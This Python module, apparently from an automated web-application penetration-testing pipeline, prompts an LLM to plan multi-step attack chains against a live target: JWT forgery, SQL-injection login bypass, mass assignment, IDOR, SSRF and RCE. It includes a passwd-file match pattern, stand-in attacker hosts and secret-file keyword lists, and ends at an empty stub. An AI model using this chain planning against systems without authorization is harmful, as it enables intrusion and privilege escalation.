"""Reason over normalized observations and build validation hypotheses.

The unattended pipeline's limited families are handled by
`reasoning.chain_contracts`: deterministic contracts bind structured route and
field evidence to profile-described request/response conventions. The model
does not produce executable plans for those families. Other catalog families
remain research/advisory code and may use the legacy model proposal path when
called directly; they are not part of the live limited-scope pipeline.
"""

import json
import math
import re
import secrets
import time as _time_mod
import urllib.parse
from reasoning.llm_client import ask_llm
from reasoning.hypothesis import Hypothesis
from config.profiles import get_profile
from reasoning.stack_compat import filter_stack_incompatible_chains
from reasoning.route_constraints import unobserved_step_paths
from validation.principal_controls import (
    IDOR_FAMILIES, ensure_chain_controls, principal_summary, privilege_rank,
)
from config.settings import (
    CHAIN_TYPES, CHAIN_DEFINITIONS, LLM_CONFIDENCE_THRESHOLD, LLM_RATE_LIMIT_DELAY,
    LLM_MAX_TOKENS,
)

# Placeholders are substituted with str.replace (not str.format) so the JSON
# braces in the template below don't need escaping.
PROMPT_TEMPLATE = """You are analyzing reconnaissance findings from an authorized security
assessment of a web application.

## Target application
Reason from the findings below and the supplied adapter conventions only. Do not infer
routes or request fields from an application's brand or from training data.

## Candidate vulnerability chain pattern
Name: "__CHAIN_TYPE__"
Definition: __CHAIN_DEF__

## Reconnaissance findings (the ONLY endpoints/data you may reference)
__FINDINGS__

## Your task
Decide whether these findings could support a working multi-step chain matching the pattern
above. If so, output the concrete HTTP steps needed to demonstrate it against the live target.

CRITICAL RULES:
1. ONLY use endpoint paths that actually appear in the findings above. NEVER invent paths.
2. Infer the login endpoint, token field, and API conventions from the findings.
3. If you cannot identify the necessary endpoints from the findings, set plausible=false.
4. The confidence score must reflect only the evidence in these specific findings.
5. When an observed script_request includes method, content_type, body_shape, or body_fields,
   follow that request contract in the proposed step; do not replace JSON with form encoding.
6. Check authentication and state prerequisites. Do not use a password-change route as a login
   route, and do not propose a protected action unless an earlier step obtains a session or token.
7. For mass assignment, use only privilege fields explicitly supported by the profile or
   observed operation semantics. Do not invent a second privilege field. Assert the exact
   configured privilege value when the registration response exposes it.
8. For JWT privilege escalation, include an ordinary-token control request to the SAME protected
   resource before the forge step. It must expect an authentication denial (401/403 or a login
   redirect). Then use the forged token on that resource and confirm a specific protected effect.
   Never use an authentication-bypass payload as the JWT chain's ordinary-token baseline.
9. For IDOR/BOLA, extract `principal_id` and `principal_role` from the authenticated response.
   The final confirmation must compare an observed object-owner field to `{{principal_id}}` with
   `json_not_equals`; a 200 response or a changed body alone does not prove cross-user access.
   Use a regular-user principal baseline; do not claim IDOR from an administrator, moderator, or
   unknown-role session.

## Step format — each step is an object with these keys:
  - "method":      HTTP method, e.g. "GET" / "POST"
  - "path":        request path starting with "/" — MUST exist in the findings
  - "headers":     object; to reuse a captured value, reference it as {{name}}
                   e.g. {"Authorization": "Bearer {{token}}"}
  - "body":        JSON object, form dict, string, or null
  - "body_format": optional "json" (default) or "form" (for application/x-www-form-urlencoded forms)
  - "params":      optional query parameters object, e.g. {"id": 1, "Submit": "Submit"}
  - "extract":     optional object mapping NAME to dot-path in JSON response,
                   e.g. {"token": "data.token"}
  - "extract_regex": optional object mapping NAME to regex pattern with capture group,
                   e.g. {"csrf": "name=['\"]user_token['\"] value=['\"]([^'\"]+)"}
  - "expect":      success criteria — any of: {"status": 200},
                   {"status_in": [200,201]}, {"json_has": "some.path"},
                   {"json_equals": {"some.path": "exact value"}},
                   {"json_not_equals": {"observed.owner.field": "{{principal_id}}"}},
                   {"body_contains": "some text"}, {"body_does_not_contain": "denied"},
                   {"body_regex": "root:.*:0:0:"},
                   {"header_has": {"Access-Control-Allow-Origin": "evil.com"}},
                   {"header_has": {"Location": "attacker.com"}}
  - "confirm":     optional final-step assertions for the claimed final effect.
                   Requires "json_equals": {"<observed outcome field>": <expected value>}.
                   Use only when the field and value establish the specific claimed outcome.
                   Status codes, missing error text, and field existence are insufficient.
                   Omit when the evidence supports only a probe observation.
  - "note":        one line stating what this step proves

## Special step for JWT forgery (only for token-forgery chains)
Instead of the HTTP keys above, a step may forge a token locally:
  {"action": "forge_jwt", "strategy": "none",
   "source": "{{captured_token}}",
   "overrides": {"<profile-defined-claim-path>": "<profile-defined-value>"},
   "bind": "candidate_token", "note": "apply the configured token test"}
Use only the strategy, claim paths, and values specified by the application contract.
The later HTTP step must use the configured header and prefix.

## Response shape (follow this FORMAT exactly — do NOT copy its example values)
{
  "plausible": true,
  "confidence": 0.85,
  "reasoning": "<why these specific findings support this chain pattern>",
  "steps": [
    {"method": "POST", "path": "<auth-endpoint from findings>",
     "headers": {"Content-Type": "application/json"},
     "body": {"<field>": "<value>"},
     "extract": {"token": "<dot.path.to.token>"},
     "expect": {"json_has": "<dot.path.to.token>"},
     "note": "<capture a credential/token via the first flaw>"},
    {"method": "GET", "path": "<protected-resource from findings>",
     "headers": {"Authorization": "Bearer {{token}}"}, "body": null,
     "expect": {"status": 200},
     "note": "<reuse the captured value to reach the second flaw>"}
  ]
}

## Rules
1. Respond with ONLY valid JSON — no markdown fences, no commentary, no trailing commas.
   Do not use unescaped double quotes inside string values (use single quotes instead).
2. If no plausible chain of this pattern exists in the findings, respond exactly:
   {"plausible": false, "confidence": 0.0, "reasoning": "<why not>"}
3. The "confidence" field (0.0 to 1.0) must reflect ONLY the evidence from the findings above.
4. For mass-assignment chains, use only privilege fields and values supplied by the
   application contract or explicit operation metadata. Abstain when the value is unknown.
5. For input probes, follow the configured probe policy and observed request format. Do not
   substitute a memorized payload when the application contract does not authorize it.
"""


def _close_truncated_json(s: str) -> str:
    """Balance unclosed braces and brackets if an LLM response was truncated."""
    in_string = False
    escape = False
    stack = []
    for c in s:
        if escape:
            escape = False
            continue
        if c == "\\":
            escape = True
            continue
        if c == '"':
            in_string = not in_string
            continue
        if in_string:
            continue
        if c in "{[":
            stack.append(c)
        elif c in "}]":
            if stack and ((c == "}" and stack[-1] == "{") or (c == "]" and stack[-1] == "[")):
                stack.pop()
    if in_string:
        s += '"'
    while stack:
        top = stack.pop()
        if top == "{":
            s += "}"
        elif top == "[":
            s += "]"
    return s


def _repair_json_syntax(s: str) -> str:
    """Clean common JSON syntax deviations emitted by LLMs:
    - Trailing commas before } and ]
    - Single-line comments (// ...) and multi-line comments (/* ... */)
    - Python identifiers True/False/None
    - Unescaped internal double quotes inside reasoning and note values
    - Truncated closing braces/brackets
    """
    # 1. Strip comments
    s = re.sub(r"/\*.*?\*/", "", s, flags=re.DOTALL)
    s = re.sub(r"(?<!:)//.*?$", "", s, flags=re.MULTILINE)

    # 2. Fix unescaped quotes inside long text fields (e.g. reasoning, note)
    def _fix_inner_quotes(match):
        prefix = match.group(1)
        content = match.group(2)
        suffix = match.group(3)
        cleaned = re.sub(r'(?<!\\)"', "'", content)
        return prefix + cleaned + suffix

    s = re.sub(
        r'("(?:reasoning|note)":\s*")(.*?)("(?:\s*,\s*"\w+"|\s*}))',
        _fix_inner_quotes,
        s,
        flags=re.DOTALL,
    )

    # 3. Remove trailing commas before closing braces/brackets
    s = re.sub(r",\s*([\]}])", r"\1", s)

    # 4. Convert Python literals to valid JSON
    s = re.sub(r"\bTrue\b", "true", s)
    s = re.sub(r"\bFalse\b", "false", s)
    s = re.sub(r"\bNone\b", "null", s)

    # 5. Balance any truncated brackets
    s = _close_truncated_json(s)
    return s


def _extract_json(text: str) -> dict | None:
    """Best-effort extraction of a JSON object from an LLM response."""
    if not text or not text.strip():
        return None
    text = text.strip()

    def _try_parse(candidate: str) -> dict | None:
        if not candidate:
            return None
        # Standard loads with strict=False (allows newlines/control chars in strings)
        try:
            val = json.loads(candidate, strict=False)
            if isinstance(val, dict):
                return val
        except Exception:
            pass

        # Try repaired version
        repaired = _repair_json_syntax(candidate)
        try:
            val = json.loads(repaired, strict=False)
            if isinstance(val, dict):
                return val
        except Exception:
            pass

        # Try jiter if available
        try:
            import jiter
            val = jiter.from_json(repaired.encode("utf-8"))
            if isinstance(val, dict):
                return val
        except Exception:
            pass

        # Try ast.literal_eval for Python dict string
        try:
            import ast
            val = ast.literal_eval(repaired)
            if isinstance(val, dict):
                return val
        except Exception:
            pass

        return None

    # 1. Direct parse attempt
    res = _try_parse(text)
    if res is not None:
        return res

    # 2. Extract from markdown code fences ```json ... ``` or ``` ... ```
    fenced_blocks = re.findall(r"```(?:json)?\s*([\s\S]*?)\s*```", text)
    for block in fenced_blocks:
        res = _try_parse(block.strip())
        if res is not None:
            return res

    # 3. Outermost brace search
    first_brace = text.find("{")
    last_brace = text.rfind("}")
    if first_brace != -1 and last_brace > first_brace:
        res = _try_parse(text[first_brace:last_brace + 1])
        if res is not None:
            return res

    # 4. If everything failed, try balancing from the first brace
    if first_brace != -1:
        res = _try_parse(text[first_brace:])
        if res is not None:
            return res

    return None


def _build_prompt(chain_type: str, findings: list[dict], profile: str = "generic",
                  principal_context: dict | None = None) -> str:
    profile_spec = get_profile(profile)
    adapter_context = {
        key: profile_spec[key]
        for key in ("registration_fields", "registration_repeat_field", "privilege_fields",
                    "login_fields", "token_paths")
        if profile_spec.get(key)
    }
    prompt = (PROMPT_TEMPLATE
              .replace("__CHAIN_TYPE__", chain_type)
              .replace("__CHAIN_DEF__", CHAIN_DEFINITIONS[chain_type])
              .replace("__FINDINGS__", json.dumps(findings, indent=2))
              + "\n\n## Adapter request conventions (not route evidence)\n"
              + json.dumps(adapter_context, indent=2))
    context = principal_summary(principal_context)
    if context:
        prompt += (
            "\n\n## Current principal from prior successful response extraction\n"
            + json.dumps(context, sort_keys=True)
            + "\nThis identity context describes the session being reused. If it already has "
              "the claimed privilege, do not propose a duplicate escalation or an IDOR claim "
              "from that session. Reuse an available session variable by its listed name, "
              "for example {{token}}; the value itself is deliberately not provided."
        )
    return prompt


_CHAIN_SIGNAL_TERMS = {
    "sqli_auth_bypass_to_idor": ("login", "auth", "signin", "sql", "inject"),
    "nosql_injection_login": ("login", "auth", "signin", "express", "node"),
    "credential_login": ("credential_exposure", "credential_candidate_available"),
    "jwt_forgery_to_admin": ("jwt", "token", "bearer", "jwk", "key"),
    "mass_assignment_to_admin": ("register", "signup", "users", "account", "role"),
    "path_traversal_to_secret_leak": ("file", "download", "include", "path", "read"),
    "ssrf_to_internal_metadata": ("fetch", "proxy", "webhook", "url", "import"),
    "cors_misconfig_to_data_theft": ("api", "user", "profile", "account", "cors"),
    "open_redirect_to_auth_theft": ("redirect", "callback", "return", "next", "oauth"),
    "idor_to_account_takeover": ("user", "profile", "account", "order", "object", "resource"),
    "multi_session_idor_read": ("object", "record", "resource", "idor", "bola"),
    "ssti_to_rce": ("render", "template", "preview", "search", "query", "greeting"),
    "python_eval_to_rce": ("python", "flask", "werkzeug", "eval", "exec", "execute",
                            "formula", "expression", "code", "calculate"),
    "php_type_juggling_to_auth_bypass": ("login", "auth", "signin", "php"),
    "insecure_deserialization_to_rce": ("serial", "object", "pickle", "deserialize", "session"),
    "race_condition_to_privilege": ("coupon", "redeem", "transfer", "claim", "activate", "vote"),
    "graphql_introspection_to_bola": ("graphql", "gql", "graph"),
    "prototype_pollution_to_privilege": ("settings", "config", "merge", "prefs", "prototype"),
    "file_upload_to_rce": ("upload", "multipart", "file_input", "enctype", "image"),
}

_FAMILY_SIGNAL_CLASSES = {
    "sqli_auth_bypass_to_idor": {"injection", "authn"},
    "path_traversal_to_secret_leak": {"exposure"},
    "cors_misconfig_to_data_theft": {"client_policy"},
    "file_upload_to_rce": {"exposure", "configuration"},
}

_FAMILY_SIGNAL_MARKERS = {
    "sqli_auth_bypass_to_idor": ("sql", "login", "auth", "signin", "inject"),
    "path_traversal_to_secret_leak": ("file", "download", "include", "traversal", ".env", "passwd"),
    "cors_misconfig_to_data_theft": ("cors", "origin", "access-control"),
    "file_upload_to_rce": ("upload", "multipart", "file_input", "enctype"),
}


def _chain_has_signal(chain_type: str, findings: list[dict]) -> bool:
    """Keep generic-target reasoning focused on evidence-bearing chain families."""
    if chain_type == "nosql_injection_login":
        node_stack = any(
            any(name in str((f.get("response_context") or {}).get("technology", "")).casefold()
                for name in ("express", "node"))
            for f in findings if isinstance(f, dict)
        )
        return node_stack and _infer_login_submission(findings) is not None
    if chain_type == "credential_login":
        exposed_pair_available = any(
            f.get("type") == "credential_exposure"
            and f.get("credential_candidate_available") is True
            for f in findings
        )
        return exposed_pair_available and _infer_login_submission(findings) is not None
    # These families require structured, evidence-bearing signals.  Do not
    # flatten arbitrary ``detail`` dictionaries: keys such as ``template``,
    # ``file_input_names`` or ``url`` can describe an unrelated CSS/HTML asset
    # and must not select an executable chain.
    structured_signals = {
        "ssti_to_rce": {
            "routes": ("/render", "/template", "/preview", "/ssti"),
            "fields": {"template", "tpl", "template_name"},
            "explicit": ("ssti", "template_injection", "template-injection"),
        },
        "file_upload_to_rce": {
            "routes": ("/upload", "/file/upload", "/attachment"),
            "fields": {"file", "upload", "attachment", "image"},
            "explicit": ("upload", "file_upload", "file-upload"),
        },
        "path_traversal_to_secret_leak": {
            "routes": ("/download", "/include", "/read", "/file", "/path", "/traversal"),
            "fields": {"file", "path", "filename", "file_path", "filepath"},
            "explicit": ("traversal", "path_traversal", "path-traversal"),
        },
        "ssrf_to_internal_metadata": {
            "routes": ("/fetch", "/proxy", "/webhook", "/import", "/url", "/load"),
            "fields": {"url", "uri", "target", "destination", "dest", "webhook"},
            "explicit": ("ssrf", "server_side_request_forgery", "server-side-request-forgery"),
        },
        "open_redirect_to_auth_theft": {
            "routes": ("/redirect", "/callback", "/oauth", "/out"),
            "fields": {"next", "return", "return_url", "redirect", "redirect_uri"},
            "explicit": ("open_redirect", "open-redirect", "redirect"),
        },
        "insecure_deserialization_to_rce": {
            "routes": ("/deserialize", "/deserial", "/serialize", "/pickle"),
            "fields": {"serialized", "serialize", "object", "pickle", "marshal"},
            "explicit": ("deserial", "pickle", "objectinputstream", "node-serialize"),
        },
    }
    signal_spec = structured_signals.get(chain_type)
    if signal_spec:
        endpoint_types = {"endpoint", "hidden_endpoint", "discovered_endpoint"}
        for finding in findings:
            if not isinstance(finding, dict):
                continue
            finding_type = str(finding.get("type") or "").casefold()
            if any(marker in finding_type for marker in signal_spec["explicit"]):
                return True
            # Nuclei preserves its classification tags separately; inspect
            # those values, never the string representation of the whole dict.
            if str(finding.get("source") or "").casefold() == "nuclei":
                tags = finding.get("tags") or []
                if isinstance(tags, str):
                    tags = re.split(r"[,\s]+", tags)
                if any(any(marker in str(tag).casefold() for marker in signal_spec["explicit"])
                       for tag in tags):
                    return True
            if finding_type not in endpoint_types:
                continue
            value = str(finding.get("value") or "").casefold()
            if any(marker in value for marker in signal_spec["routes"]):
                return True
            detail = finding.get("detail")
            if not isinstance(detail, dict):
                continue
            names = []
            for key in ("input_names", "body_fields", "parameter_names"):
                values = detail.get(key) or []
                if isinstance(values, str):
                    values = [values]
                names.extend(str(item).casefold() for item in values)
            if any(name in signal_spec["fields"] for name in names):
                return True
            if chain_type == "file_upload_to_rce":
                file_fields = detail.get("file_input_names") or []
                enctype = str(detail.get("enctype") or "").casefold()
                if file_fields or "multipart/form-data" in enctype:
                    return True
        return False
    terms = _CHAIN_SIGNAL_TERMS.get(chain_type, ())
    corpus = " ".join(
        str(value).lower()
        for finding in findings
        for value in (finding.get("type", ""), finding.get("value", ""),
                      finding.get("source", ""), finding.get("detail", ""),
                      finding.get("response_context", ""))
    )
    return any(term in corpus for term in terms)


def _chain_is_supported(chain_type: str, findings: list[dict], profile: str) -> bool:
    """Require positive evidence and request conventions before planning a family."""
    if chain_type == "jwt_forgery_to_admin":
        profile_spec = get_profile(profile)
        workflow = profile_spec.get("jwt_workflow")
        login_values = profile_spec.get("login_field_values")
        if not isinstance(workflow, dict) or not isinstance(login_values, dict):
            return False
        expected = (
            (profile_spec.get("login_path"), profile_spec.get("login_method")),
            (profile_spec.get("protected_path"), profile_spec.get("protected_method")),
        )
        for expected_path, expected_method in expected:
            if not isinstance(expected_path, str) or not expected_path:
                return False
            route = _route_path(expected_path)
            method = str(expected_method or "").upper()
            if not any(
                    isinstance(item, dict)
                    and item.get("type") in {
                        "endpoint", "hidden_endpoint", "discovered_endpoint", "declared_endpoint",
                    }
                    and _route_path(_clean_path(item.get("value"))) == route
                    and isinstance(item.get("detail"), dict)
                    and str(item["detail"].get("method") or "").upper() == method
                    for item in findings):
                return False
        return True
    if chain_type == "multi_session_idor_read":
        workflow = get_profile(profile).get("idor_workflow")
        if not isinstance(workflow, dict):
            return False
        required = ["register_path", "login_path", "object_path"]
        if workflow.get("create_mode") == "request":
            required.append("create_path")
        observed = []
        for item in findings:
            if not isinstance(item, dict) or item.get("type") not in {
                    "endpoint", "hidden_endpoint", "discovered_endpoint", "declared_endpoint"}:
                continue
            observed.append(_route_path(_clean_path(item.get("value"))))

        def route_was_observed(expected):
            route = _route_path(expected)
            if not isinstance(route, str):
                return False
            pattern = re.sub(r"\\\{[A-Za-z_][A-Za-z0-9_]*\\\}", r"[^/]+",
                             re.escape(route))
            return any(re.fullmatch(pattern, found_path) for found_path in observed
                       if isinstance(found_path, str))

        return all(route_was_observed(workflow.get(key)) for key in required)
    if chain_type in {"nosql_injection_login", "credential_login"}:
        return _chain_has_signal(chain_type, findings)
    if chain_type == "mass_assignment_to_admin":
        profile_spec = get_profile(profile)
        privilege_values = profile_spec.get("privilege_values", {})
        privilege_fields = set(profile_spec.get("privilege_fields", ()))
        privilege_fields.update(privilege_values if isinstance(privilege_values, dict) else ())
        expected_routes = (
            ("register_path", "register_method", "POST"),
            ("login_path", "login_method", "POST"),
            ("protected_path", "protected_method", "GET"),
        )
        routes_match = True
        for path_key, method_key, default_method in expected_routes:
            expected_path = profile_spec.get(path_key)
            expected_method = str(profile_spec.get(method_key) or default_method).upper()
            if not isinstance(expected_path, str) or not expected_path:
                routes_match = False
                break
            matching = [item for item in findings if isinstance(item, dict)
                        and item.get("type") in {"endpoint", "hidden_endpoint",
                                                  "discovered_endpoint", "declared_endpoint"}
                        and _route_path(_clean_path(item.get("value"))) == _route_path(expected_path)]
            if not any(
                    isinstance(item.get("detail"), dict)
                    and str(item["detail"].get("method") or "").upper() == expected_method
                    for item in matching):
                routes_match = False
                break
        configured_values = profile_spec.get("privilege_values", {})
        complete_profile = (
            isinstance(profile_spec.get("registration_assertion"), dict)
            and bool(profile_spec.get("registration_assertion"))
            and isinstance(profile_spec.get("admin_confirmation"), dict)
            and bool(profile_spec.get("admin_confirmation"))
            and isinstance(configured_values, dict)
            and bool(privilege_fields & set(configured_values))
        )
        return bool(privilege_fields) and complete_profile and routes_match
    return bool(get_profile(profile).get("allow_unsignaled_chains") or
                _chain_has_signal(chain_type, findings))


def _family_has_llm_signal(chain_type: str, findings: list[dict]) -> bool:
    """Avoid an LLM call when retrieved findings cannot support the family."""
    expected_classes = _FAMILY_SIGNAL_CLASSES.get(chain_type)
    if not expected_classes:
        return True
    for finding in findings:
        if finding.get("primary_class") not in expected_classes:
            continue
        markers = _FAMILY_SIGNAL_MARKERS.get(chain_type)
        if not markers:
            return True
        def value_text(value) -> str:
            if isinstance(value, dict):
                return " ".join(value_text(item) for item in value.values())
            if isinstance(value, (list, tuple, set)):
                return " ".join(value_text(item) for item in value)
            return str(value or "")

        corpus = " ".join(value_text(finding.get(key, "")).lower()
                          for key in ("type", "value", "source", "detail", "response_context"))
        if any(marker in corpus for marker in markers):
            return True
    return False


def _fallback_is_route_bound(hypothesis: Hypothesis, findings: list[dict]) -> bool:
    """Require every fallback route to be observed or profile-declared."""
    return bool(hypothesis.steps) and not unobserved_step_paths(hypothesis.steps, findings)


def _unique_id() -> str:
    """Generate a unique string per run (used for registration email uniqueness)."""
    return str(int(_time_mod.time() * 1000))


def _build_profile_jwt_hypothesis(findings: list[dict], profile_spec: dict) -> Hypothesis | None:
    """Build a bounded JWT test only from explicitly supplied contract values."""
    workflow = profile_spec.get("jwt_workflow")
    login_path = profile_spec.get("login_path")
    protected_path = profile_spec.get("protected_path")
    login_values = profile_spec.get("login_field_values")
    if not isinstance(workflow, dict) or not isinstance(login_values, dict):
        return None
    required = (
        login_path, protected_path, workflow.get("token_path"),
        workflow.get("auth_header"), workflow.get("strategy"),
    )
    if not all(isinstance(value, str) and value for value in required):
        return None

    runtime_secrets = {}
    login_body = {}
    for index, (field, value) in enumerate(sorted(login_values.items())):
        variable = f"jwt_login_value_{index + 1}"
        login_body[field] = "{{" + variable + "}}"
        runtime_secrets[variable] = value

    login_method = str(profile_spec.get("login_method") or "POST").upper()
    protected_method = str(profile_spec.get("protected_method") or "GET").upper()
    content_type = str(profile_spec.get("login_content_type") or "")
    auth_header = workflow["auth_header"]
    auth_prefix = workflow.get("auth_prefix", "")
    token_path = workflow["token_path"]
    baseline_statuses = list(workflow["baseline_denial_statuses"])
    success_statuses = list(workflow["success_statuses"])
    confirmation = workflow["confirmation"]
    strategy = workflow["strategy"]
    overrides = workflow["claim_overrides"]
    steps = [
        {
            "step_id": "ordinary-login",
            "method": login_method,
            "path": login_path,
            "headers": {"Content-Type": content_type},
            "body": login_body,
            "expect": {"json_has": token_path},
            "extract": {"ordinary_session_token": token_path},
        },
        {
            "step_id": "ordinary-access-control",
            "method": protected_method,
            "path": protected_path,
            "headers": {
                auth_header: auth_prefix + "{{ordinary_session_token}}",
            },
            "expect": {"status_in": baseline_statuses},
            "principal_control": "privilege_denied",
            "note": "The ordinary session must be denied on the protected read.",
        },
        {
            "step_id": "local-token-candidate",
            "action": "forge_jwt",
            "strategy": strategy,
            "source": "{{ordinary_session_token}}",
            "overrides": overrides,
            "bind": "candidate_session_token",
        },
        {
            "step_id": "protected-read-with-candidate",
            "method": protected_method,
            "path": protected_path,
            "headers": {
                auth_header: auth_prefix + "{{candidate_session_token}}",
            },
            "expect": {"status_in": success_statuses},
            "confirm": confirmation,
            "principal_control_target": True,
        },
    ]
    route_paths = {_route_path(login_path), _route_path(protected_path)}
    used = [
        item for item in findings
        if isinstance(item, dict)
        and item.get("type") in {
            "endpoint", "hidden_endpoint", "discovered_endpoint", "declared_endpoint",
        }
        and _route_path(_clean_path(item.get("value"))) in route_paths
    ]
    return Hypothesis(
        chain_type="jwt_forgery_to_admin",
        findings_used=used,
        reasoning=(
            "The supplied application contract defines an ordinary login, a protected read, "
            "a bounded unsigned-token test, and an exact privileged response effect."
        ),
        steps=steps,
        source="profile_contract",
        confidence=0.0,
        runtime_secrets=runtime_secrets,
    )


def _clean_path(val: str | None) -> str | None:
    """Ensures a path string is relative (starting with '/'), stripping any scheme/host."""
    if not val:
        return val
    if val.startswith("http://") or val.startswith("https://"):
        parsed = urllib.parse.urlparse(val)
        res = parsed.path
        if parsed.query:
            res += f"?{parsed.query}"
        return res if res.startswith("/") else f"/{res}"
    return val if val.startswith("/") else f"/{val}"


def _route_path(path: str | None) -> str:
    """Return a normalized path without query or fragment for route matching."""
    cleaned = _clean_path(path or "") or ""
    try:
        return urllib.parse.urlsplit(cleaned).path.rstrip("/").casefold() or "/"
    except ValueError:
        return cleaned.split("?", 1)[0].rstrip("/").casefold() or "/"


def _is_login_endpoint(path: str | None) -> bool:
    """Recognize login routes while excluding password-management routes."""
    route = _route_path(path)
    segments = set(route.split("/"))
    if segments & {"change-password", "reset-password", "forgot-password", "register",
                   "signup", "sign-up", "logout", "password-change"}:
        return False
    return bool(segments & {"login", "signin", "sign-in", "authenticate"})


def _observed_profile_path(findings: list[dict], profile_spec: dict, key: str) -> str | None:
    """Use an adapter-preferred path only when its route is observed or declared."""
    preferred = _clean_path(profile_spec.get(key))
    if not preferred:
        return None
    normalized = _route_path(preferred)
    for finding in findings:
        if finding.get("type") not in ("endpoint", "hidden_endpoint", "discovered_endpoint",
                                         "declared_endpoint"):
            continue
        value = _clean_path(finding.get("value"))
        if value and _route_path(value) == normalized:
            return value
    return None


def _login_route_has_evidence(finding: dict) -> bool:
    """Do not treat an untyped SPA HTML page as an observed login submission."""
    detail = finding.get("detail") if isinstance(finding.get("detail"), dict) else {}
    if str(detail.get("method") or "").upper() == "POST":
        return True
    context = finding.get("response_context")
    if isinstance(context, dict):
        return not (context.get("status") == 200
                    and str(context.get("media_type") or "").casefold().startswith("text/html"))
    return True


def _infer_login_path(findings: list[dict], profile: str = "generic") -> str | None:
    """Select an observed login endpoint from the profile or request evidence."""
    profile_spec = get_profile(profile)
    preferred = _observed_profile_path(findings, profile_spec, "login_path")
    if preferred:
        preferred_finding = next((finding for finding in findings
                                  if _route_path(finding.get("value")) == _route_path(preferred)), None)
        if preferred_finding and _login_route_has_evidence(preferred_finding):
            return preferred
    submission = _infer_login_submission(findings, profile=profile)
    if submission:
        return submission["path"]
    candidates = []
    for index, finding in enumerate(findings):
        if finding.get("type") not in ("endpoint", "hidden_endpoint", "discovered_endpoint",
                                         "declared_endpoint"):
            continue
        value = _clean_path(finding.get("value"))
        if (not value or not _is_login_endpoint(value)
                or not _login_route_has_evidence(finding)):
            continue
        segments = set(_route_path(value).split("/"))
        rank = 0 if "login" in segments else 1 if segments & {"signin", "sign-in"} else 2
        candidates.append((rank, index, value))
    return min(candidates)[2] if candidates else None


def _infer_login_submission(findings: list[dict], profile: str = "generic") -> dict | None:
    """Return a discovered POST login route and its observed request shape."""
    profile_spec = get_profile(profile)
    user_names = {"email", "username", "user", "login",
                  str(profile_spec.get("login_identity_field") or "email").casefold()}
    password_names = {"password", "pass", "pwd",
                      str(profile_spec.get("login_password_field") or "password").casefold()}
    candidates = []
    for finding in findings:
        if finding.get("type") not in ("endpoint", "hidden_endpoint", "discovered_endpoint",
                                         "declared_endpoint"):
            continue
        value = str(finding.get("value") or "")
        path = _clean_path(value)
        if not path:
            continue
        lowered = path.lower()
        if any(marker in lowered for marker in ("/register", "/signup", "/reset", "/forgot")):
            continue
        detail = finding.get("detail") if isinstance(finding.get("detail"), dict) else {}
        input_names = []
        for key in ("input_names", "body_fields", "parameter_names"):
            values = detail.get(key) or []
            if isinstance(values, str):
                values = [values]
            if isinstance(values, (list, tuple, set)):
                input_names.extend(str(name).casefold() for name in values)
        has_user = bool(user_names.intersection(input_names))
        has_password = bool(password_names.intersection(input_names))
        login_named = _is_login_endpoint(path)
        if not login_named and not (has_user and has_password):
            continue
        method = str(detail.get("method") or "").upper()
        if not method:
            match = re.search(r"\bmethod=([A-Z]+)", str(finding.get("detail") or ""), re.I)
            method = match.group(1).upper() if match else ""
        # Require observed POST semantics; a path name alone is not evidence
        # that the route accepts a login submission.
        if method != "POST":
            continue
        content_type = str(detail.get("content_type") or detail.get("enctype") or "").lower()
        if "multipart/form-data" in content_type:
            continue
        form_mode = (
            detail.get("reference_kind") == "form"
            or "application/x-www-form-urlencoded" in content_type
            or str(detail.get("body_shape") or "").casefold() == "form"
        )
        username_field = next((name for name in input_names if name in user_names), "email")
        password_field = next((name for name in input_names if name in password_names), "password")
        candidates.append({
            "path": path,
            "method": "POST",
            "form": form_mode,
            "username_field": username_field,
            "password_field": password_field,
        })
    return candidates[0] if candidates else None


def _infer_register_path(findings: list[dict], profile: str = "generic") -> str | None:
    """Guess the most likely registration endpoint from the findings."""
    preferred = _observed_profile_path(findings, get_profile(profile), "register_path")
    if preferred:
        return preferred
    candidates = [
        f["value"] for f in findings
        if f.get("type") in ("endpoint", "hidden_endpoint", "discovered_endpoint",
                              "declared_endpoint")
        and any(kw in _route_path(f.get("value"))
                for kw in ("/register", "/signup", "/users", "/account/create"))
    ]
    return _clean_path(candidates[0]) if candidates else None


def _finding_status(finding: dict) -> int | None:
    context = finding.get("response_context")
    if isinstance(context, dict) and isinstance(context.get("status"), int):
        return context["status"]
    detail = finding.get("detail")
    match = re.search(r"\bstatus=(\d{3})\b", str(detail or ""), re.I)
    return int(match.group(1)) if match else None


def _infer_protected_path(findings: list[dict], skip: set | None = None,
                          profile: str = "generic") -> str | None:
    """Pick a plausible protected/admin endpoint from findings (not the login/register path)."""
    skip = skip or set()
    clean_skip = {_clean_path(s) for s in skip}
    preferred = _observed_profile_path(findings, get_profile(profile), "protected_path")
    if preferred:
        match = next((f for f in findings
                      if _clean_path(f.get("value")) == preferred), None)
        if match and (_route_path(preferred) not in {_route_path(s) for s in clean_skip}
                      or _finding_status(match) in (401, 403)):
            return preferred
    for f in findings:
        v = _clean_path(f.get("value", ""))
        if f.get("type") not in ("endpoint", "hidden_endpoint", "discovered_endpoint",
                                  "declared_endpoint"):
            continue
        route = _route_path(v)
        protected_name = any(kw in route for kw in (
            "/admin", "/users", "/account", "/profile", "/dashboard", "/manage"
        ))
        if protected_name and (route not in {_route_path(s) for s in clean_skip}
                               or _finding_status(f) in (401, 403)):
            return v
    # A status-only protected signal is accepted only when paired with a
    # resource-shaped route. A random 401 endpoint is not an admin oracle.
    for f in findings:
        v = _clean_path(f.get("value", ""))
        route = _route_path(v)
        if (route not in {_route_path(s) for s in clean_skip}
                and _finding_status(f) in (401, 403)
                and any(part in route for part in ("/admin", "/users", "/profile"))):
            return v
    return None


def _request_format_for_path(path: str, findings: list[dict]) -> str:
    """Infer a request encoding from the matching endpoint's own evidence."""
    route = _route_path(path)
    for finding in findings:
        if _route_path(finding.get("value")) != route:
            continue
        detail = finding.get("detail") if isinstance(finding.get("detail"), dict) else {}
        content_type = str(detail.get("content_type") or detail.get("enctype") or "").casefold()
        if "application/x-www-form-urlencoded" in content_type:
            return "form"
        if "application/json" in content_type or detail.get("body_shape") == "json":
            return "json"
        if detail.get("reference_kind") == "form":
            return "form"
    return "form" if _route_path(path).endswith(".php") else "json"


def _infer_file_param_path(findings: list[dict]) -> str:
    """Find an endpoint that handles files or documents, or return a standard test path."""
    for f in findings:
        v = _clean_path(f.get("value", ""))
        if any(kw in v.lower() for kw in ("/file", "/doc", "/download", "/read", "/view", "/include", "/page")):
            return v
    return "/download?file="


def _infer_upload_form(findings: list[dict]) -> tuple[str | None, str | None]:
    """Return a discovered multipart form route and its file field, if present."""
